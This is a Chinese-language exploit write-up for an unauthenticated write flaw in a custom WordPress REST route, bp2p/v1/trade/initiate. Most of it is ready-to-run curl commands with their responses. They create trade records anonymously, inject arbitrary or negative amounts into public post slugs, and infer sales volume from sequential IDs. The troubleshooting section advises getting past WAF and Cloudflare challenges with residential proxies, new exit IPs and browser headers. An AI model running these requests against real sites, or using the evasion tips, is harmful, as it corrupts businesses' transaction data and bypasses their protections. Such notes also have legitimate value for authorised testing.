# WordPress 自研 REST /wp-json/bp2p/v1/trade/initiate 未授权写入

## 前置条件
- 目标为 WordPress，注册了自研 REST 命名空间 `bp2p/v1`（`/wp-json/bp2p/...`）。
- 路由 `trade/initiate` 的 `permission_callback` 缺失或恒真（未做 `current_user_can` / nonce 校验）。
- 无需账号、Cookie、Nonce；站点可被 Cloudflare 前置，但该路由未被 WAF/质询拦截。

## 请求 / 命令
```bash
# ① 未授权写入：空 JSON body 即可（无参数校验时）
curl -s -X POST 'https://<TARGET>/wp-json/bp2p/v1/trade/initiate' \
  -H 'Content-Type: application/json' \
  -d '{}'
# → HTTP 200  {"status":"pending","trade_id":48940}
```

原始请求/响应：
```
POST /wp-json/bp2p/v1/trade/initiate HTTP/2
Host: <TARGET>
Content-Type: application/json

{}

HTTP/2 200
{"status":"pending","trade_id":48940}
```

## 判据
- HTTP 200 且响应体含 `"status":"pending"` 与顺序自增 `trade_id` → 未授权写入成立。
- `trade_id` 连续自增：多次请求可侧信道推断站点真实交易量/规模（业务量序列泄露）。
- 响应头 `x-litespeed-purge` 含 `PT.bp2p_trade, bp2p_trade` → 确证写入的是 bp2p_trade 自定义文章类型，`trade_id` 即 WP post ID。

## 补充实测：amount 参数篡改（客户端完全可控，含负数）
服务端对 amount 无类型/范围/符号校验，JSON 与表单编码均可，落库值原样进交易标题/slug 且匿名可回读：
```bash
# 正常大数
curl -s -X POST 'https://<TARGET>/wp-json/bp2p/v1/trade/initiate' \
  -H 'Content-Type: application/json' -d '{"amount":111111}'
# → HTTP 200 {"status":"pending","trade_id":48957}

# 回读验证：顺序 post ID → 301 → slug 里就是提交的金额
curl -sI 'https://<TARGET>/?p=48957'
# → HTTP/2 301  Location: https://<TARGET>/bp2p_trade/sell-111111-by/

# 负数字符串同样落库
curl -s -X POST 'https://<TARGET>/wp-json/bp2p/v1/trade/initiate' \
  -H 'Content-Type: application/json' -d '{"amount":"-123.45"}'
# → HTTP 200 {"status":"pending","trade_id":48961}
# GET /?p=48961 → 301 Location: https://<TARGET>/bp2p_trade/sell-123-45-by/
```
判定：amount 原样写入公开归档标题（格式 `sell-<amount>-by-<seller>`）→ 存在可批量伪造/污染交易金额的匿名写通道，且与前端 CPT 归档导出通道联动（归档枚举另见同库「WordPress CPT 前端归档匿名全量导出」条目）。

## 阴性对照（必做，排除统一拦截 / 伪 200）
对照同站其它自研写接口，确认是 bp2p 路由单独缺鉴权，而非站点统一放行或 WAF 伪 200：
```
# 对照 1：401 = 有权限校验
curl -s -X POST 'https://<TARGET>/wp-json/wallet/v1/save-address' \
  -H 'Content-Type: application/json' -d '{}'
# → HTTP 401 {"code":"wallet_auth_required","message":"Authentication required.","data":{"status":401}}

# 对照 2：401 = 有权限校验
curl -s -X POST 'https://<TARGET>/wp-json/wpok/wpum/v1/records' \
  -H 'Content-Type: application/json' -d '{}'
# → HTTP 401 {"code":"rest_forbidden","message":"WPOK: Permission Denied.","data":{"status":401}}
```
两条对照均 401、目标路由 200 → 坐实 `bp2p` 命名空间该路由是单点鉴权缺失。

## 失败时的常见原因
- **404**：命名空间/路由名不同。先 `GET /wp-json/` 看根路由表的 `namespaces`，再 `GET /wp-json/<ns>/` 列该命名空间路由清单。
- **401/403**：站点已补 `permission_callback`，或 WAF 规则拦截；换出口 IP / 带常规浏览器 UA 复测区分。
- **非 JSON / Cloudflare 质询页**：前置 CDN 质询，换住宅代理或带完整浏览器头。
- **返回参数错误（400）而非 401**：说明权限已放行、仅缺参数——此时该路由确属可匿名触达，写类接口需构造最小合法 body 并评估副作用后再测。

## 影响
- 匿名向业务交易表写入垃圾记录（数据污染，可干扰对账/风控）。
- `trade_id` 顺序自增回显 → 泄露交易序列与业务规模。
- amount 客户端可控（含负数/字符串）→ 可批量伪造交易金额并公开可见。